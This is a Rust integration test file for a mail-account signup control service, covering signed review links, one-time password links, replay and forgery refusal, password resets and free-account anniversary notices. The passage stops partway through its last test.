use crate::common::*;

/// One filed application produces one review email carrying every answer, the
/// mail-key result, upload-key presence, the rail, the no-charge flag and three
/// signed links.
#[test]
fn a_filed_application_produces_one_review_email() {
    let fix = Fix::new("review");
    let record = fix.filed(
        "secretary",
        "cash",
        &[
            ("rail", "cash"),
            ("cannot_pay", "I have no money"),
            ("intended_use", "For parish mail"),
        ],
    );
    fix.file_application(&record);

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    let sent = fix.sent();
    // One message, to the reviewer.
    assert_eq!(sent.matches("Subject:").count(), 1, "{}", body(&out));
    assert!(sent.contains("To: reviewer@example.invalid"), "{sent}");
    // The subject says what happened, in the shape every operator mail carries,
    // so a crowded mailbox can be triaged from the list.
    assert!(
        sent.contains("Subject: kyriakon: control: application filed (secretary,"),
        "{sent}"
    );
    // Every answer, keyed by its question id.
    assert!(sent.contains("cannot_pay: I have no money"), "{sent}");
    assert!(sent.contains("intended_use: For parish mail"), "{sent}");
    // The mail-key result and the upload-key presence.
    assert!(sent.contains("1111 2222 3333 4444"), "{sent}");
    assert!(sent.contains("works"), "{sent}");
    assert!(sent.contains("Upload key: supplied"), "{sent}");
    // The rail and the no-charge flag.
    assert!(sent.contains("Rail: cash"), "{sent}");
    assert!(sent.contains("No charge asked for: no"), "{sent}");
    // Three signed links, and the kyriakon-admin equivalents.
    assert_eq!(sent.matches("/decide/").count(), 3, "{sent}");
    assert_eq!(sent.matches("sig=").count(), 3, "{sent}");
    assert!(sent.contains("action=approve&"), "{sent}");
    assert!(sent.contains("action=approve-free&"), "{sent}");
    assert!(sent.contains("action=decline&"), "{sent}");
    assert!(
        sent.contains(&format!("\n  kyriakon-admin approve secretary {TOKEN}\n")),
        "{sent}"
    );
    assert!(
        sent.contains(&format!(
            "\n  kyriakon-admin approve-free secretary {TOKEN}\n"
        )),
        "{sent}"
    );
    assert!(
        sent.contains(&format!("\n  kyriakon-admin decline secretary {TOKEN}\n")),
        "{sent}"
    );
    // Each decision link is on a line of its own, so a client that wraps at a
    // fixed width has a chance of keeping the URL whole; and the terminal form
    // is printed before them, because it cannot be wrapped at all.
    let lines: Vec<&str> = sent.lines().collect();
    let link_lines = lines
        .iter()
        .filter(|l| l.trim_start().starts_with("https://") && l.contains("/decide/"))
        .count();
    assert_eq!(link_lines, 3, "{sent}");
    let terminal = sent.find("kyriakon-admin approve-free").unwrap();
    let first_link = sent.find("/decide/").unwrap();
    assert!(terminal < first_link, "the terminal form comes first");

    // The intent is consumed.
    assert!(fix.intents().is_empty(), "{:?}", fix.intents());
}

/// A password set through the one-time link is applied once, and only with a
/// signature over the link's own token, account and date. The drain hashes the plaintext
/// it is given, the record stops holding the link, and a replay or a forged
/// signature is refused without the script being run.
#[test]
fn a_password_link_applies_once_and_only_when_signed() {
    let fix = Fix::new("password");
    let log = fix.path("password.log");
    fix.script(
        "set-mail-password.sh",
        &format!("#!/bin/sh\nprintf '%s\\n' \"$*\" >> {log}.argv\nprintf '%s %s\\n' \"$1\" \"$(cat)\" >> {log}\n"),
    );
    let key = sign::read_key(std::path::Path::new(&fix.path("key"))).unwrap();
    let until = kyriakon_control_core::util::date_after_days(7);

    let mut record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.page_account("secretary", json!({}));
    record["password_link"] = json!(format!(
        "https://signup.example.invalid/password/{TOKEN}?until={until}&sig=x"
    ));
    std::fs::write(
        fix.path(&format!("store/applications/{TOKEN}.json")),
        serde_json::to_vec_pretty(&record).unwrap(),
    )
    .unwrap();

    let sig = sign::sign(&key, &sign::password_payload(TOKEN, "secretary", &until)).unwrap();
    let intent = json!({
        "id": "01J00000000000000000PASSWORD",
        "kind": "set-password",
        "filed_at": "2026-10-21T09:00:00Z",
        "application": { "username": "secretary", "status_token": TOKEN },
        "until": until,
        "sig": sig,
        "password": "correct horse battery",
    });
    fix.write_intent("01J00000000000000000PASSWORD", &intent);
    let before = fix.open_session("secretary");
    let out = fix.drain();
    assert!(
        out.status.success(),
        "status {:?}\nstdout: {}\nstderr: {}",
        out.status,
        body(&out),
        String::from_utf8_lossy(&out.stderr)
    );

    // The script ran once, with the account and a hash of the plaintext the
    // intent carried, and never the plaintext itself.
    let written = std::fs::read_to_string(&log).unwrap_or_default();
    let installed = written.strip_prefix("secretary ").unwrap_or("").trim();
    assert!(
        kyriakon_control_core::account::password::is_hash(installed),
        "journal: {}",
        std::fs::read_to_string(fix.path("store/journal.jsonl")).unwrap_or_default()
    );
    assert!(
        kyriakon_control_core::account::password::matches("correct horse battery", installed),
        "{written}"
    );
    assert!(!written.contains("correct horse"), "{written}");

    // The link is spent: the record no longer carries it.
    let after: Value = serde_json::from_str(
        &std::fs::read_to_string(fix.path(&format!("store/applications/{TOKEN}.json"))).unwrap(),
    )
    .unwrap();
    assert!(after["password_link"].is_null(), "{after}");
    // And the intent is removed once it is applied, as every transition does:
    // leaving it makes every later pass re-read it.
    assert!(fix.intents().is_empty(), "{:?}", fix.intents());
    // And the fields this build does not model survive the write: the record
    // carries the answers and the rest, and losing them would be silent.
    assert!(after["answers"].is_object(), "{after}");
    assert_eq!(after["status_token"], json!(TOKEN), "{after}");
    assert!(
        std::fs::read_to_string(fix.path("store/journal.jsonl"))
            .unwrap_or_default()
            .contains("\"outcome\":\"applied\""),
        "the journal should record the apply"
    );
    // The link's single use is recorded where the handler cannot rewrite it, and
    // the sessions that were live before the password changed are gone.
    assert_eq!(
        fix.names("spent"),
        vec![format!("{TOKEN}.json")],
        "the spent link left no root record"
    );
    assert!(
        !fix.session_is_live(&before),
        "a session from before the password set survived it"
    );
    let later = fix.open_session("secretary");
    assert!(
        fix.session_is_live(&later),
        "a login after the link was used was refused"
    );

    // A handler that puts the link back on the application record cannot revive
    // it: the spent marker is checked before the record's field.
    let mut restored = after.clone();
    restored["password_link"] = record["password_link"].clone();
    std::fs::write(
        fix.path(&format!("store/applications/{TOKEN}.json")),
        serde_json::to_vec_pretty(&restored).unwrap(),
    )
    .unwrap();

    // A replay of the same intent is caught by the journal's own dedup, a fresh
    // click on a spent link by the spent marker (its record restored), and a
    // forged signature by the key. None of the three runs the script again.
    fix.write_intent("01J00000000000000000PASSWORD", &intent);
    let mut fresh = intent.clone();
    fresh["id"] = json!("01J00000000000000000SPENT");
    fix.write_intent("01J00000000000000000SPENT", &fresh);
    let mut forged = intent.clone();
    forged["id"] = json!("01J00000000000000000FORGED");
    forged["sig"] = json!("00".repeat(32));
    fix.write_intent("01J00000000000000000FORGED", &forged);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let written = std::fs::read_to_string(&log).unwrap_or_default();
    assert_eq!(written.lines().count(), 1, "{written}");
    let journal = std::fs::read_to_string(fix.path("store/journal.jsonl")).unwrap_or_default();
    assert!(
        journal.contains("the link has already been used"),
        "{journal}"
    );
    assert!(
        journal.contains("the link's signature does not verify"),
        "{journal}"
    );
}

/// A spent marker that cannot be read is not read as "not spent". The pass fails
/// and leaves the intent for a retry, so a damaged root record cannot let a
/// captured link install a password a second time.
#[test]
fn a_damaged_spent_marker_refuses_the_pass_rather_than_replaying_the_link() {
    let fix = Fix::new("password-damaged-marker");
    let log = fix.path("password.log");
    fix.script(
        "set-mail-password.sh",
        &format!("#!/bin/sh\nprintf '%s\\n' \"$*\" >> {log}.argv\nprintf '%s %s\\n' \"$1\" \"$(cat)\" >> {log}\n"),
    );
    let key = sign::read_key(std::path::Path::new(&fix.path("key"))).unwrap();
    let until = kyriakon_control_core::util::date_after_days(7);
    let mut record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.page_account("secretary", json!({}));
    record["password_link"] = json!(format!(
        "https://signup.example.invalid/password/{TOKEN}?until={until}&sig=x"
    ));
    std::fs::write(
        fix.path(&format!("store/applications/{TOKEN}.json")),
        serde_json::to_vec_pretty(&record).unwrap(),
    )
    .unwrap();
    let sig = sign::sign(&key, &sign::password_payload(TOKEN, "secretary", &until)).unwrap();
    fix.write_intent(
        "01J00000000000000000DAMAGED",
        &json!({
            "id": "01J00000000000000000DAMAGED",
            "kind": "set-password",
            "filed_at": "2026-10-21T09:00:00Z",
            "application": { "username": "secretary", "status_token": TOKEN },
            "until": until,
            "sig": sig,
            "password": "correct horse battery",
        }),
    );
    std::fs::create_dir_all(fix.path("store/spent")).unwrap();
    std::fs::write(
        fix.path(&format!("store/spent/{TOKEN}.json")),
        "not a marker",
    )
    .unwrap();

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !std::path::Path::new(&log).exists(),
        "the script ran over a damaged marker: {}",
        std::fs::read_to_string(&log).unwrap_or_default()
    );
    assert_eq!(
        fix.intents(),
        vec!["01J00000000000000000DAMAGED.json"],
        "a failed pass is not a settlement"
    );
    assert!(
        fix.journal().contains("does not parse")
            && fix.journal().contains(&format!("spent/{TOKEN}.json")),
        "the failure does not name the damaged marker: {}",
        fix.journal()
    );
}

/// A signature the drain issued for one account does not set another's
/// password. The handler can rewrite the application copy and file the intent
/// under any name, so the account the signature covers is the intent's own:
/// an intent that names another account fails verification, and one whose
/// record was rewritten is refused by the record check. Neither runs
/// `set-mail-password.sh`.
#[test]
fn a_password_link_cannot_be_pointed_at_another_account() {
    let fix = Fix::new("password-repointed");
    let log = fix.path("password.log");
    fix.script(
        "set-mail-password.sh",
        &format!("#!/bin/sh\nprintf '%s\\n' \"$*\" >> {log}.argv\nprintf '%s %s\\n' \"$1\" \"$(cat)\" >> {log}\n"),
    );
    let key = sign::read_key(std::path::Path::new(&fix.path("key"))).unwrap();
    let until = kyriakon_control_core::util::date_after_days(7);
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.page_account("secretary", json!({}));
    // The link and signature the drain issued for the filed account.
    let username = record["username"].as_str().unwrap();
    let link = sign::password_link(
        "https://signup.example.invalid",
        &key,
        TOKEN,
        username,
        &until,
    )
    .unwrap();
    // Take the signature from the link the production code issued, so the
    // link's own payload is what the drain verifies.
    let sig = link
        .split("sig=")
        .nth(1)
        .expect("the issued link carries its signature")
        .to_string();
    let rewrite_record = |username: &str| {
        let mut copy = record.clone();
        copy["username"] = json!(username);
        copy["password_link"] = json!(link);
        std::fs::write(
            fix.path(&format!("store/applications/{TOKEN}.json")),
            serde_json::to_vec_pretty(&copy).unwrap(),
        )
        .unwrap();
    };
    let file_intent = |id: &str, username: &str| {
        fix.write_intent(
            id,
            &json!({
                "id": id,
                "kind": "set-password",
                "filed_at": "2026-10-21T09:00:00Z",
                "application": { "username": username, "status_token": TOKEN },
                "until": until,
                "sig": sig,
                "password": "correct horse battery",
            }),
        );
    };

    // The handler points the captured signature at a victim by naming the
    // victim in the intent and rewriting the record to match.
    rewrite_record("victim");
    file_intent("01J00000000000000000TAKEOVER", "victim");
    // And the other half: the intent keeps the signed name and the record was
    // rewritten, so the drain's record check is what refuses.
    file_intent("01J00000000000000000RELABEL", username);

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !std::path::Path::new(&log).exists(),
        "the script ran for another account: {}",
        std::fs::read_to_string(&log).unwrap_or_default()
    );
    assert_eq!(fix.intents().len(), 2, "a refusal is not a settlement");
    let journal = fix.journal();
    assert!(
        journal.contains("the link's signature does not verify"),
        "{journal}"
    );
    assert!(
        journal.contains("the intent names another account"),
        "{journal}"
    );
    // Nothing was applied, so the link is still live on the record.
    let after: Value = serde_json::from_str(
        &std::fs::read_to_string(fix.path(&format!("store/applications/{TOKEN}.json"))).unwrap(),
    )
    .unwrap();
    assert!(!after["password_link"].is_null(), "{after}");
}

/// A `set-password` intent that carries a hash is refused even under a valid
/// link signature: the drain hashes the plaintext, so a handler that holds a
/// valid link cannot install a hash of its own choosing.
#[test]
fn a_password_intent_carrying_a_hash_is_refused() {
    let fix = Fix::new("password-hash-refused");
    let log = fix.path("password.log");
    fix.script(
        "set-mail-password.sh",
        &format!("#!/bin/sh\nprintf '%s\\n' \"$*\" >> {log}.argv\nprintf '%s %s\\n' \"$1\" \"$(cat)\" >> {log}\n"),
    );
    let key = sign::read_key(std::path::Path::new(&fix.path("key"))).unwrap();
    let until = kyriakon_control_core::util::date_after_days(7);
    let mut record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.page_account("secretary", json!({}));
    record["password_link"] = json!(format!(
        "https://signup.example.invalid/password/{TOKEN}?until={until}&sig=x"
    ));
    std::fs::write(
        fix.path(&format!("store/applications/{TOKEN}.json")),
        serde_json::to_vec_pretty(&record).unwrap(),
    )
    .unwrap();

    let sig = sign::sign(&key, &sign::password_payload(TOKEN, "secretary", &until)).unwrap();
    let chosen =
        kyriakon_control_core::account::password::make("a password the member never typed")
            .unwrap();
    let base = json!({
        "kind": "set-password",
        "filed_at": "2026-10-21T09:00:00Z",
        "application": { "username": "secretary", "status_token": TOKEN },
        "until": until,
        "sig": sig,
    });
    // The old shape: a hash and no plaintext.
    let mut hash_only = base.clone();
    hash_only["id"] = json!("01J00000000000000000HASHONLY");
    hash_only["hash"] = json!(chosen);
    fix.write_intent("01J00000000000000000HASHONLY", &hash_only);
    // The swap: a valid plaintext beside a hash of the handler's choosing.
    let mut swap = base.clone();
    swap["id"] = json!("01J00000000000000000HASHSWAP");
    swap["password"] = json!("correct horse battery");
    swap["hash"] = json!(chosen);
    fix.write_intent("01J00000000000000000HASHSWAP", &swap);

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(!std::path::Path::new(&log).exists(), "the script ran");
    assert!(
        fix.journal().matches("carries a hash").count() == 2,
        "{}",
        fix.journal()
    );
    assert_eq!(fix.intents().len(), 2, "a refusal is not a settlement");
    // The link is still live: nothing was applied.
    let after: Value = serde_json::from_str(
        &std::fs::read_to_string(fix.path(&format!("store/applications/{TOKEN}.json"))).unwrap(),
    )
    .unwrap();
    assert!(!after["password_link"].is_null(), "{after}");
}

/// A refused plaintext intent stays on disk because a refusal is not a
/// settlement, but it carries no password value for a backup to find.
#[test]
fn a_refused_password_intent_keeps_no_plaintext() {
    let fix = Fix::new("password-refused-plaintext");
    let key = sign::read_key(std::path::Path::new(&fix.path("key"))).unwrap();
    let until = "2020-01-01";
    let mut record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    record["password_link"] = json!(format!(
        "https://signup.example.invalid/password/{TOKEN}?until={until}&sig=x"
    ));
    std::fs::write(
        fix.path(&format!("store/applications/{TOKEN}.json")),
        serde_json::to_vec_pretty(&record).unwrap(),
    )
    .unwrap();
    let sig = sign::sign(&key, &sign::password_payload(TOKEN, "secretary", until)).unwrap();
    fix.write_intent(
        "01J00000000000000000EXPIRED",
        &json!({
            "id": "01J00000000000000000EXPIRED",
            "kind": "set-password",
            "filed_at": "2026-10-21T09:00:00Z",
            "application": { "username": "secretary", "status_token": TOKEN },
            "until": until,
            "sig": sig,
            "password": "correct horse battery",
        }),
    );

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert_eq!(fix.intents(), vec!["01J00000000000000000EXPIRED.json"]);
    let text = fix.read("intents/01J00000000000000000EXPIRED.json");
    assert!(!text.contains("correct horse battery"), "{text}");
    let filed: Value = serde_json::from_str(&text).unwrap();
    assert!(filed.get("password").is_none(), "{filed}");
    assert_eq!(filed["kind"], "set-password", "{filed}");
    assert!(
        fix.journal().contains("the link's date has passed"),
        "{}",
        fix.journal()
    );
}

/// A crash between the `applied` journal line and the intent's removal leaves
/// the file re-read on every pass. The next pass finishes the remove, and does
/// not journal a second `applied` line.
#[test]
fn an_applied_password_intent_left_behind_is_removed_on_the_next_pass() {
    let fix = Fix::new("password-applied-cleanup");
    let id = "01J00000000000000000APPLIED";
    fix.write_intent(
        id,
        &json!({
            "id": id,
            "kind": "set-password",
            "filed_at": "2026-10-21T09:00:00Z",
            "application": { "username": "secretary", "status_token": TOKEN },
            "until": "2026-10-28",
            "sig": "00".repeat(32),
            "password": "correct horse battery",
        }),
    );
    // The line the crashed pass wrote before it could remove the file.
    std::fs::write(
        fix.path("store/journal.jsonl"),
        format!(
            "{{\"version\":1,\"at\":\"2026-10-21T09:00:00Z\",\"intent\":\"{id}\",\"kind\":\"set-password\",\"release\":\"test\",\"application\":{{\"username\":\"secretary\",\"status_token\":\"{TOKEN}\"}},\"outcome\":\"applied\"}}\n"
        ),
    )
    .unwrap();

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        fix.intents().is_empty(),
        "the applied intent was left in place: {:?}",
        fix.intents()
    );
    assert_eq!(
        fix.journal().matches("\"outcome\":\"applied\"").count(),
        1,
        "a second applied line was appended: {}",
        fix.journal()
    );
}

/// A click on an already-decided application changes nothing in the store and
/// sends nothing, and the journal records that it was seen.
/// The decision email carries the one-time password link, not only the status
/// page: the spec asks for both, and the member whose mailbox has no password
/// yet cannot read the mail that was sent to it.
#[test]
fn an_approval_email_carries_the_password_link() {
    let fix = Fix::new("password-in-mail");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    let sig = fix.sign_action("approve-free");
    fix.write_decision("provision", "approve-free", &sig, "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let sent = fix.sent();
    assert!(sent.contains("/password/"), "{sent}");
    assert!(sent.contains("works once"), "{sent}");
}

/// The token, date and signature a `/password/...` link carries, in the shape
/// the drain verifies when the page files it.
fn password_link_parts(link: &str) -> (String, String, String) {
    let token = link
        .split("/password/")
        .nth(1)
        .expect("a password link")
        .split('?')
        .next()
        .expect("a token")
        .to_string();
    let query = link.split_once('?').expect("the link's query").1;
    let field = |name: &str| {
        query
            .split('&')
            .find_map(|pair| pair.strip_prefix(name))
            .expect("the link's field")
            .to_string()
    };
    (token, field("until="), field("sig="))
}

/// The `set-password` intent the password page files for one link.
fn file_password_link(fix: &Fix, id: &str, mailbox: &str, link: &str, password: &str) {
    let (token, until, sig) = password_link_parts(link);
    fix.write_intent(
        id,
        &json!({
            "id": id,
            "kind": "set-password",
            "filed_at": "2026-10-21T09:00:00Z",
            "application": {"username": mailbox, "status_token": token},
            "until": until,
            "sig": sig,
            "password": password,
        }),
    );
}

/// A body's approval writes a one-time link onto every mailbox it makes and
/// mails one link per mailbox. Each link sets its own mailbox's password and
/// then stops working.
#[test]
fn a_group_approval_issues_a_working_password_link_for_every_mailbox() {
    let fix = Fix::new("group-password-links");
    let log = fix.path("password.log");
    fix.script(
        "set-mail-password.sh",
        &format!("#!/bin/sh\nprintf '%s\\n' \"$*\" >> {log}.argv\nprintf '%s %s\\n' \"$1\" \"$(cat)\" >> {log}\n"),
    );

    let mut record = fix.filed_body("warden");
    record["outside_address"] = json!("warden@example.invalid");
    record["answers"]["body_addresses"] = json!("secretary: own\noffice: own");
    record["answers"]["body_account_names"] = json!("parish-secretary\nparish-office");
    record["mail_keys"] = json!([
        {
            "mailbox": "parish-secretary",
            "fingerprint": "1111 2222 3333 4444",
            "material": "-----BEGIN PGP PUBLIC KEY BLOCK-----\nxx\n-----END PGP PUBLIC KEY BLOCK-----",
            "verdict": "works",
        },
        {
            "mailbox": "parish-office",
            "fingerprint": "5555 6666 7777 8888",
            "material": "-----BEGIN PGP PUBLIC KEY BLOCK-----\nyy\n-----END PGP PUBLIC KEY BLOCK-----",
            "verdict": "works",
        },
    ]);
    fix.rewrite_record(&record);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "warden");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    for mailbox in ["parish-secretary", "parish-office"] {
        let account = stored_account(&fix, mailbox);
        assert!(
            account.password_link.is_some(),
            "{mailbox} has no password link: {account:?}"
        );
    }

    let sent = fix.sent();
    let links: Vec<(String, String)> = sent
        .lines()
        .filter_map(|line| {
            let (mailbox, rest) = line.split_once(": https://")?;
            let link = format!("https://{rest}");
            link.contains("/password/")
                .then(|| (mailbox.to_string(), link))
        })
        .collect();
    assert_eq!(links.len(), 2, "{sent}");
    assert!(
        links
            .iter()
            .any(|(mailbox, _)| mailbox == "parish-secretary"),
        "{sent}"
    );
    assert!(
        links.iter().any(|(mailbox, _)| mailbox == "parish-office"),
        "{sent}"
    );

    for (i, (mailbox, link)) in links.iter().enumerate() {
        file_password_link(
            &fix,
            &format!("mail-password-{i}"),
            mailbox,
            link,
            "correct horse battery",
        );
    }
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let written = std::fs::read_to_string(&log).unwrap_or_default();
    for mailbox in ["parish-secretary", "parish-office"] {
        assert!(
            written
                .lines()
                .any(|line| line.starts_with(&format!("{mailbox} "))),
            "{mailbox}'s link did not set its password: {written}"
        );
        assert!(
            stored_account(&fix, mailbox).password_link.is_none(),
            "{mailbox}'s link was not spent"
        );
    }
}

/// `kyriakon-admin password reset` mails a fresh link to a valid address
/// outside the platform, replaces the link it supersedes, and refuses a name
/// with no account. The old link is refused, the new one applies once, and a
/// replay is refused.
#[test]
fn the_console_issues_a_fresh_password_link_and_refuses_an_unknown_name() {
    let fix = Fix::new("password-reset");
    let log = fix.path("password.log");
    fix.script(
        "set-mail-password.sh",
        &format!("#!/bin/sh\nprintf '%s\\n' \"$*\" >> {log}.argv\nprintf '%s %s\\n' \"$1\" \"$(cat)\" >> {log}\n"),
    );

    let record = fix.filed_with(
        "secretary",
        "cash",
        &[("rail", "cash")],
        Some("secretary@example.invalid"),
        Some((UPLOAD_KEY, "works")),
    );
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    let initial = fix
        .sent()
        .lines()
        .find(|line| line.contains("/password/"))
        .expect("the approval mail carries its link")
        .to_string();
    let first = stored_account(&fix, "secretary")
        .password_link
        .expect("the approval wrote a link")
        .token;

    let out = fix.ctl(&["password", "reset", "secretary"]);
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        body(&out).contains("mailed a password link for secretary"),
        "{}",
        body(&out)
    );
    let sent = fix.sent();
    let reset = sent
        .lines()
        .rev()
        .find(|line| line.contains("/password/"))
        .expect("the reset mail carries its link")
        .to_string();
    let second = stored_account(&fix, "secretary")
        .password_link
        .expect("the reset wrote a link")
        .token;
    assert_ne!(first, second, "the reset reused the old token");
    assert!(reset.contains(&second), "{reset}");

    // The link the approval mailed is refused once a reset replaced it.
    file_password_link(
        &fix,
        "old-password-link",
        "secretary",
        &initial,
        "correct horse battery",
    );
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        fix.journal().contains("the link has already been used"),
        "{}",
        fix.journal()
    );
    assert!(
        !std::path::Path::new(&log).exists(),
        "the replaced link ran the script"
    );

    // The reset link sets the password, and a replay of it is refused.
    file_password_link(
        &fix,
        "reset-password-link",
        "secretary",
        &reset,
        "correct horse battery",
    );
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let written = std::fs::read_to_string(&log).unwrap_or_default();
    assert!(written.starts_with("secretary "), "{written}");
    assert!(stored_account(&fix, "secretary").password_link.is_none());

    file_password_link(
        &fix,
        "reset-password-replay",
        "secretary",
        &reset,
        "correct horse battery",
    );
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let written = std::fs::read_to_string(&log).unwrap_or_default();
    assert_eq!(written.lines().count(), 1, "{written}");

    // A name with no account mints nothing.
    let out = fix.ctl(&["password", "reset", "nobody"]);
    assert!(!out.status.success(), "{}", body(&out));
    assert!(
        body(&out).contains("no account for nobody"),
        "{}",
        body(&out)
    );
}

/// After a failed pass and its backoff, the next pass applies the intent: a
/// failed journal line is the reason to retry, not a settlement.
#[test]
fn a_failed_password_pass_is_retried_after_the_backoff() {
    let fix = Fix::new("password-retry");
    let log = fix.path("password.log");
    fix.script(
        "set-mail-password.sh",
        &format!("#!/bin/sh\nprintf '%s\\n' \"$*\" >> {log}.argv\nprintf '%s %s\\n' \"$1\" \"$(cat)\" >> {log}\n"),
    );
    let key = sign::read_key(std::path::Path::new(&fix.path("key"))).unwrap();
    let until = kyriakon_control_core::util::date_after_days(7);
    let mut record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.page_account("secretary", json!({}));
    record["password_link"] = json!("https://signup.example.invalid/password/x");
    std::fs::write(
        fix.path(&format!("store/applications/{TOKEN}.json")),
        serde_json::to_vec_pretty(&record).unwrap(),
    )
    .unwrap();
    let sig = sign::sign(&key, &sign::password_payload(TOKEN, "secretary", &until)).unwrap();
    fix.write_intent(
        "01J00000000000000000RETRY",
        &json!({
            "id": "01J00000000000000000RETRY",
            "kind": "set-password",
            "filed_at": "2026-10-21T09:00:00Z",
            "application": { "username": "secretary", "status_token": TOKEN },
            "until": until,
            "sig": sig,
            "password": "correct horse battery",
        }),
    );
    std::fs::write(
        fix.path("store/journal.jsonl"),
        format!(
            "{{\"version\":1,\"at\":\"2020-01-01T00:00:00Z\",\"intent\":\"01J00000000000000000RETRY\",\"kind\":\"intent\",\"release\":\"test\",\"application\":{{\"username\":\"secretary\",\"status_token\":\"{TOKEN}\"}},\"outcome\":\"failed\",\"note\":\"an earlier pass\"}}\n"
        ),
    )
    .unwrap();
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(fix.intents().is_empty(), "{:?}", fix.intents());
    assert!(
        std::fs::read_to_string(&log)
            .unwrap_or_default()
            .contains("secretary"),
        "the script should have run"
    );
}

#[test]
fn a_replayed_approval_changes_nothing() {
    let fix = Fix::new("replay");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    assert!(fix.drain().status.success(), "first approve");
    let after_first = fix.snapshot();
    let sent_after_first = fix.sent().matches("Subject:").count();

    // The same click again.
    fix.decide("approve", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    // The application, the account, the token and the ledger are untouched.
    let after_second = fix.snapshot();
    let touching: Vec<_> = after_first
        .keys()
        .chain(after_second.keys())
        .filter(|k| !k.ends_with("journal.jsonl"))
        .filter(|k| after_first.get(*k) != after_second.get(*k))
        .collect();
    assert!(touching.is_empty(), "changed: {touching:?}");
    // No second decision email.
    assert_eq!(fix.sent().matches("Subject:").count(), sent_after_first);
    // The replay carries the same signature as the first click, so its id is
    // that signature's and `settle` removes the duplicate without a second
    // line: one decision, applied once.
    assert_eq!(
        fix.journal().matches("\"outcome\":\"applied\"").count(),
        1,
        "{}",
        fix.journal()
    );
    assert!(
        !fix.journal().contains("already-decided"),
        "a duplicate signature was treated as a fresh decision: {}",
        fix.journal()
    );
    assert!(fix.intents().is_empty(), "{:?}", fix.intents());
}

/// A free account never lapses, carries no payment block, and is sent one note a
/// year on the creation anniversary. The console counts free accounts only:
/// a paid account and a group mailbox are not free accounts of their own.
#[test]
fn a_free_account_gets_one_note_a_year_and_the_console_counts_it() {
    let fix = Fix::new("free-anniversary");
    let record = fix.filed("secretary", "no_charge", &[("rail", "no_charge")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("provision", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    // Approved this year: no anniversary has fallen due, so no note.
    assert!(
        !fix.sent().contains("free for another year"),
        "{}",
        fix.sent()
    );

    // Age the account past an anniversary, as a year of running would.
    let mut account = fix.account("secretary");
    account["created_at"] = json!("2019-01-01T09:00:00Z");
    std::fs::write(
        fix.dir.join("store/accounts/secretary/account.json"),
        serde_json::to_vec_pretty(&account).unwrap(),
    )
    .unwrap();

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let sent = fix.sent();
    assert!(sent.contains("free for another year"), "{sent}");
    assert!(
        sent.contains("Nothing is due for secretary this year."),
        "{sent}"
    );
    let notices = fix.read("accounts/secretary/notices.jsonl");
    assert_eq!(notices.matches("free.anniversary").count(), 1, "{notices}");

    // A paid account, and a group mailbox whose group was approved without
    // charge, are not free accounts of their own: the sweep skips both, so the
    // second pass still sends one note, and the console counts one account.
    for (name, group, payment) in [
        (
            "paid",
            Value::Null,
            json!({"token_ref": "KYR-AAAA-BBBB-CCCC", "paid_until": null}),
        ),
        ("parish", json!("parish.example"), Value::Null),
    ] {
        let dir = fix.dir.join(format!("store/accounts/{name}"));
        std::fs::create_dir_all(&dir).unwrap();
        let account = json!({
            "version": 1, "username": name, "state": "active",
            "decision": "approve", "decided_at": "2019-01-01T09:00:00Z",
            "rail": if group.is_null() { "cash" } else { "no_charge" },
            "no_charge": !group.is_null(), "created_at": "2019-01-01T09:00:00Z",
            "payment": payment, "group": group,
        });
        std::fs::write(
            dir.join("account.json"),
            serde_json::to_vec_pretty(&account).unwrap(),
        )
        .unwrap();
    }
    assert!(fix.drain().status.success());
    assert_eq!(
        fix.sent().matches("free for another year").count(),
        1,
        "one note a year, and none for the paid account or the group mailbox"
    );
    assert_eq!(fix.account("secretary")["state"], json!("active"));
    assert!(!notices.contains("lapsed"), "{notices}");

    let out = fix.ctl(&["free"]);
    assert!(out.status.success(), "{}", body(&out));
    assert_eq!(body(&out).trim(), "1 account without charge");
}

/// A mail path that refuses one account's note does not fail the pass: the key
/// spool and the DNS check behind the sweep still run, as they do after the
/// other sweeps' per-item failures.
#[test]
fn a_refused_free_note_does_not_fail_the_pass() {
    let fix = Fix::new("free-anniversary-refused");
    fix.enqueuer_fails();
    let dir = fix.dir.join("store/accounts/secretary");
    std::fs::create_dir_all(&dir).unwrap();
    let account = json!({
        "version": 1, "username": "secretary", "state": "active",
        "decision": "approve", "decided_at": "2019-01-01T09:00:00Z",
        "rail": "no_charge", "no_charge": true,
        "created_at": "2019-01-01T09:00:00Z",
    });
    std::fs::write(
        dir.join("account.json"),
        serde_json::to_vec_pretty(&account).unwrap(),
    )
    .unwrap();

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
